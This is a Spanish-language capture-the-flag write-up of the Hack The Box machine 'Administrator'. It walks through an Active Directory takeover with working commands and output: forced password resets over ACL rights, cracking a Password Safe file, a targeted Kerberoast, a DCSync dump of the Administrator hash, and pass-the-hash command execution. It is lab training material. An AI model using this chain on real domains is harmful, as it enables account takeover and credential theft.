---
creator: nohh022
pubDatetime: 2026-12-18T01:00:00Z
title: Administrator HTB
slug: administrator-htb
platform: HTB
ogImage: ../../assets/images/htb/administrator/administrator.jpg
featured: true
tags:
  - windows server 
  - active directory
  - bloodhound
  - dcsync
description:
  Write up de la máquina Administrator de la plataforma Hack The Box (HTB)
---

## Información General

![logo](../../assets/images/htb/administrator/administrator.jpg)

## Table of contents

## Enumeración

La máquina Administrator tiene la ip **10.129.3.70**  

Disponemos de las credenciales **Olivia** : **ichliebedich**

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn 10.129.3.70

PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 20XX-XX-XX XX:XX:XXZ)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: XhXXm01s
| smb2-time: 
|   date: 20XX-XX-XXT01:XX:XX
|_  start_date: N/A
```

### Sincronización horario Windows Server

En el análisis de **nmap** observamos un **clock-skew**, es decir, hay un desfase entre la hora del Windows Server y la de nuestra máquina. Para solucionarlo, deshabilitamos la sincronización automática con **timedatectl** y sincronizamos la hora con el Windows Server mediante **rdate**.

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.3.70
```


### Samba

Agregamos la ip de la máquina junto con el domnio administrator.htb a nuestro **/etc/hosts**.

```bash
echo '10.129.3.70 administrator.htb' | tee -a /etc/hosts
```


Empleamos **NetExec** para validar en el servicio de Samba las credenciales que se nos proporcionan.

```bash
nxc smb administrator.htb -u Olivia -p ichliebedich
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\Olivia:ichliebedich 
```

Las credenciales son válidas. Empleamos las credenciales para listar los recursos compartidos de samba.

```bash
nxc smb administrator.htb -u Olivia -p ichliebedich --shares
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\Olivia:ichliebedich 
SMB         10.129.3.70     445    DC               [*] Enumerated shares
SMB         10.129.3.70     445    DC               Share           Permissions     Remark
SMB         10.129.3.70     445    DC               -----           -----------     ------
SMB         10.129.3.70     445    DC               ADMIN$                          Remote Admin
SMB         10.129.3.70     445    DC               C$                              Default share
SMB         10.129.3.70     445    DC               IPC$            READ            Remote IPC
SMB         10.129.3.70     445    DC               NETLOGON        READ            Logon server share 
SMB         10.129.3.70     445    DC               SYSVOL          READ            Logon server share
``` 

No encontramos nada interesante.

### BloodHound

Vamos a utilizar **bloodhound-python** para recopilar información sobre las estructura del **Active Directory** (**AD**).

```bash
bloodhound-python -d 'administrator.htb' -u 'Olivia' -p 'ichliebedich' -ns 10.129.3.70 -c all --zip
```

Esto nos genera un archivo .zip que subimos a **BloodHound** para visualizar gráficamente las relaciones entre los objectos del domino, así como, los **DACL** y **ACE**.

En **BloodHound** encontramos una ruta para convertirnos en el usuario **Benjamin** iniciando desde el usuario **Olivia**.

![bloodhound-1](../../assets/images/htb/administrator/bloodhound-1.jpg)

## Movimento Lateral 
### Olivia -> Michael (GenericAll)

**Olivia** posee el permiso **GenericAll** sobre el usuario **Michael**. Este permiso le proporciona un control total a nuestro usuario sobre **Michael**. Por lo tanto, podemos modificar su contraseña.

```bash
bloodyad --host '10.129.3.70' -u 'Olivia' -p 'ichliebedich' set password 'michael' 'Test1234!'
```

Comprobamos que la nueva contraseña de **Michael** es válida.

```bash
nxc smb administrator.htb -u Michael -p 'Test1234!'
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\Michael:Test1234! 
```


### Michael -> Benjamin (ForgeChangePassword)

**Michael** dispone del permiso **ForgeChangePassword** sobre el usuario **Benjamin**. Con este permiso podemos cambiar la contraseña de **Benjamin**.

```bash
bloodyad --host '10.129.3.70' -u 'Michael' -p 'Test1234!' set password 'Benjamin' 'Test1234!'
```

Comprobamos que el cambio de contraseña se ha realizado correctamente.

```bash
nxc smb administrator.htb -u Benjamin -p 'Test1234!'
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\Benjamin:Test1234!
```



### Benjamin -> Emily

Utilizamos las credenciales de **Benjamin** para conectarnos al servicio **FTP**.

```bash 
ftp administrator.htb
Connected to administrator.htb.
220 Microsoft FTP Service
Name (administrator.htb:kali): benjamin
331 Password required
Password:  Test1234!
230 User logged in.

ftp> ls
10-05-24  08:13AM                  952 Backup.psafe3
ftp> get Backup.psafe3
```

Encontramos un archivo `Backup.psafe3`.

Al intentar abrirlo nos pide una contraseña, así que, usamos **John The Ripper** junto con el diccionario **rockyou** para averiguarla.

Primero, generamos el hash.

```bash
pwsafe2john Backup.psafe3 > pwsafe-hash.txt
```

A continuación, empleamos **John The Ripper**.

```bash
john pwsafe-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

tekieromucho    
```

Usamos **pwsafe** para abrir el archivo y accedemos con la contraseña `tekieromucho`. 

```bash
pwsafe Backup.psafe3
```

![pwsafe](../../assets/images/htb/administrator/pwsafe.jpg)

Encontramos un listado de usuarios con sus respectivas contraseñas. Nos interesa obtener la contraseña de **emily**.

Para ello, hacemos doble click sobre su nombre, lo que copiará la contraseña a nuestra clipboard. Es importante guardar esta contraseña en un archivo, ya que, al cerrar pwsafe, el contenido de la clipboard no estará disponible.

Comprobamos la validez de la contraseña.

```bash
nxc winrm administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
WINRM       10.129.3.70     5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:administrator.htb) 
WINRM       10.129.3.70     5985   DC               [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb (Pwn3d!)

nxc smb administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb
```


Accedemos al servicio Winrm con las credenciales de **Emily**.

``` bash
evil-winrm -i administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'

PS C:\Users\emily\Documents> dir ..\Desktop

    Directory: C:\Users\emily\Desktop
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        10/30/2024   2:23 PM           2308 Microsoft Edge.lnk
-ar---        XXZ/XX/20XX   5:49 PM             34 user.txt
```



### Emily -> Ethan (GenericWrite)

Volvemos a revisar **BloodHound** y observamos que **emily** dispone del permiso **GenericWrite** sobre el usuario **ethan**. Este permiso permite modificar la mayoría de atributos de otro objeto, en nuestro caso, modificaremos el atributo **ServicePrincipalName** (**SPN**). 

![bloodhound-2](../../assets/images/htb/administrator/bloodhound-2.jpg)

Para abusar de él, vamos a emplear **targetedKerberoast** del repositorio de Github del usuario **ShutdownRepo**:

- https://github.com/ShutdownRepo/targetedKerberoast

Este script añade un **SPN** al usuario **Ethan** y posteriormente, solicita un **Ticket-Granting Server** (**TGS**) de **Kerberos** que contiene el hash de la contraseña del usuario.

Usamos **targetedKerberoast** y conseguimos el hash de ethan.

```bash
 python3 targetedKerberoast.py -v -d 'administrator.htb' -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'

 [*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (ethan)
[+] Printing hash for (ethan)
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$73d1fea5698ab33db...<SNIP>...551d2784d8f1d6db101495e4
[VERBOSE] SPN removed successfully for (ethan)
```


Guardamos todo el hash en un archivo y volvemos a emplear **John The Ripper** para obtener la contraseña en texto plano.

```bash
john ethan-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

limpbizkit     
```


Obtenemos la contraseña **limpbizkit** y comprobamos su validez. 

```bash
nxc smb administrator.htb -u ethan -p 'limpbizkit'
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\ethan:limpbizkit
```


## Escalada de Privilegios
### Administrator (DCSync Attack)

Regresamos a **BloodHound** y averiguamos que el usuario **Ethan** posee los permisos **GetChangesInFilteredSet**, **GetChangesAll** y **GetChanges** sobre el dominio **Administrator.htb**.

![bloodhound-3](../../assets/images/htb/administrator/bloodhound-3.jpg)

Estos permisos:
- GetChanges: permite solicitar cambios en los objetos del AD.
- GetChangesAll: permite solicitar la replicación de todos los datos del AD, incluyendo los hashes de contraseñas.
- GetChangesInFilteredSet: permite replicar atributos pertenecientes al conjunto de atributos filtrados (**Filtered Attribute Set**). 

Con estos permisos podemos realizar un **DCSync Attack** para suplantar al Domain Controller (**DC**) y obtener el **NTLM Hash** del usuario Administrator.

Para ello, empleamos **impacket-secretsdump**.

```bash
impacket-secretsdump -just-dc-user Administrator 'administrator.htb/ethan:limpbizkit@10.129.3.70'

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3dc553ce4b9fd20bd016e098d2d2fd2e:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:9d453509ca9b7bec02ea8c2161d2d340fd94bf30cc7e52cb94853a04e9e69664
Administrator:aes128-cts-hmac-sha1-96:08b0633a8dd5f1d6cbea29014caea5a2
Administrator:des-cbc-md5:403286f7cdf18385
[*] Cleaning up...
```

Utilizamos NetExec para realizar un **Pass the Hash** (**PtH**) y comprobar la validez del **NTLM Hash** obtenido.

```bash
nxc smb administrator.htb -u Administrator -H '3dc553ce4b9fd20bd016e098d2d2fd2e'
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\Administrator:3dc553ce4b9fd20bd016e098d2d2fd2e (Pwn3d!)
```

El hash es válido, así que, mediante **NetExec** leemos el directorio del usuario Administrator.

```bash
nxc smb administrator.htb -u Administrator -H '3dc553ce4b9fd20bd016e098d2d2fd2e' -x 'dir C:\Users\Administrator\Desktop'
SMB         10.129.3.70     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.3.70     445    DC               [+] administrator.htb\Administrator:3dc553ce4b9fd20bd016e098d2d2fd2e (Pwn3d!)
SMB         10.129.3.70     445    DC               [+] Executed command via wmiexec
SMB         10.129.3.70     445    DC                Directory of C:\Users\Administrator\Desktop
SMB         10.129.3.70     445    DC               11/01/2024  01:47 PM    <DIR>          .
SMB         10.129.3.70     445    DC               10/22/2024  10:46 AM    <DIR>          ..
SMB         10.129.3.70     445    DC               XX/XX/20XX  05:49 PM                34 root.txt
```
